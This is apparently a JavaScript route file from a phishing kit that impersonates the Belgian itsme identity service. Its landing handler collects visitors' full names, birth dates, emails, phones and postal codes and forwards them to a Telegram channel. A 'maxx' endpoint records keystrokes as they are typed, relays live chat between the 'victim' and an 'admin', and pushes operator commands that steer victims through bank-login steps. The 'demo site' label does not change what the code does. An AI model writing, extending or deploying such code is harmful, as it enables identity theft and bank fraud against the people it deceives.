'use strict';
/**
 * routes/landing.js — landing itsme (checkout/landing.php) + endpoint maxx.php
 */
const crypto = require('crypto');
const cfg = require('../lib/config');
const util = require('../lib/util');
const page = require('../lib/page');
const db = require('../lib/db');
const store = require('../lib/store');
const tg = require('../lib/tg');
const i18n = require('../lib/landing-i18n');
const tpl = require('../lib/tpl');
const { visitors } = require('./checkout');

async function landing(req, res, S) {
  if (req.query.lang && ['fr', 'en', 'nl', 'de'].includes(req.query.lang)) {
    S.lang = req.query.lang;
    return page.redirect(res, 'landing.php');
  }
  S.funnel_entry = true;
  const lang = S.lang || 'fr';

  if (req.method === 'POST') {
    const f = req.body || {};
    const ip = util.clientIp(req);
    const fullname = String(f.fullname || f.name || '').trim();
    const dob = String(f.dob || '').trim();
    const email = String(f.email || '').trim();
    const phone = String(f.phone || '').trim();
    const zip = String(f.zip || f.address || '').trim();

    const message = '/-- ITSME LANDING --/ ' + ip + '\r\n'
      + 'Nom complet : ' + fullname + '\r\n'
      + 'Date de naissance : ' + dob + '\r\n'
      + 'Email : ' + email + '\r\n'
      + 'Téléphone : ' + phone + '\r\n'
      + 'Code Postal : ' + zip + '\r\n'
      + 'Lang : ' + lang + '\r\n'
      + '/-- END ITSME LANDING --/';

    await db.mergeResults(ip, {
      'Full name': fullname, 'Birth date': dob, Email: email,
      Phone: phone, Zip: zip, Lang: lang.toUpperCase(),
    });
    db.saveVisitor(ip, 'itsme-landing');

    const vtoken = crypto.randomBytes(8).toString('hex');
    await db.updateData('data', { token: vtoken }, { ip });
    S.vtoken = vtoken;
    Object.assign(S, { last_page: 'phone', full_name: fullname, birth_date: dob, email, phone, zip, lang });

    await tg.notify(req, message, ip);

    const next = 'secure/index.php?redirection=choose&t=' + vtoken;
    if (f.direct) return page.redirect(res, next);
    return page.json(res, { redirect: next });
  }

  return page.html(req, res, 'checkout/landing', tpl.buildCtx(req, S, {
    lang, t: i18n[lang] || i18n.fr,
    note: lang === 'nl' ? 'demowebsite, niet officieel'
      : lang === 'en' ? 'demo site, not official'
        : lang === 'de' ? 'Demo-Website, nicht offiziell' : 'site de démonstration, non officiel',
  }));
}

const GIF = Buffer.from('R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7', 'base64');

/* ── endpoint du tunnel : heartbeat / saisie / chat (maxx.php) ─── */
async function maxx(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Cache-Control', 'no-store, no-cache, must-revalidate');
  const gif = () => { res.writeHead(200, { 'Content-Type': 'image/gif' }); res.end(GIF); };
  if (req.method === 'OPTIONS') return page.text(res, 'ok');

  const q = req.query;
  const b = req.body || {};
  const ajax = util.cleanText(q.ajax || b.ajax || '', 12);
  const ip = util.cleanIp(q.ip || b.ip || '') || util.clientIp(req);

  if (ajax === 'chat') {
    const a = util.cleanText(q.a || b.a || 'list', 4);
    if (a === 'send') {
      const text = util.cleanText(b.text || q.text || '', 1200);
      let img = String(b.img || q.img || '');
      img = /^data:image\/(png|jpe?g|webp|gif);base64,[A-Za-z0-9+/=\s]+$/.test(img) ? img.replace(/\s+/g, '') : '';
      if (!text && !img) return page.json(res, { ok: true, list: [] });
      await store.addChat(ip, 'c', text, img);
      await store.touchVisitor(ip, 'chat');
      if (cfg.tgRelayChat) {
        tg.send(`💬 <code>${util.h(ip)}</code>\n${util.h(text || '[image]')}\n<i>/chat ${ip} votre réponse</i>`);
      }
      return page.json(res, { ok: true });
    }
    const rows = await store.listChat(ip);
    return page.json(res, {
      ok: true,
      list: rows.slice(-60).map((r) => ({ f: r.dir === 'a' ? 'admin' : 'c', t: r.msg || '', img: r.img || '' })),
    });
  }

  if (ajax === 'typing') {
    const label = util.cleanText(q.l || q.f || b.l || '', 60);
    const value = util.cleanText(q.v || b.v || '', 1200);
    if (label) {
      await store.mergeResults(ip, { ['⌨ ' + label]: value });
    }
    await store.touchVisitor(ip, util.cleanText(q.p || b.p || '', 200));
    return gif();
  }

  if (ajax === 'cmd') {
    await store.touchVisitor(ip, util.cleanText(q.p || b.p || '', 200));
    const victim = await store.getVictim(ip);
    const goto = victim ? String(victim.goto || '').trim() : '';

    const bnk = String(q.bnk || b.bnk || '').toUpperCase().replace(/[^A-Za-z0-9._-]/g, '');
    if (bnk && (!victim || String(victim.bnk || '').toUpperCase() !== bnk)) {
      await store.patchVictim(ip, { bnk });
    }

    /* `victim.goto` n'est renseigné que par d'anciens flux : on ne le re-pousse
       que s'il n'y a pas déjà une commande en attente, sinon on réarme en boucle
       une étape déjà consommée */
    const pending = (await store.getGoto(ip, true))
      || (victim && victim.ip && victim.ip !== ip ? await store.getGoto(victim.ip, true) : '');
    if (goto && goto !== '0' && victim && !pending) {
      await store.setGoto(ip, goto.replace(/[\r\n]+/g, ' '));
    }
  }
  return gif();
}

module.exports = { landing, maxx, visitors };
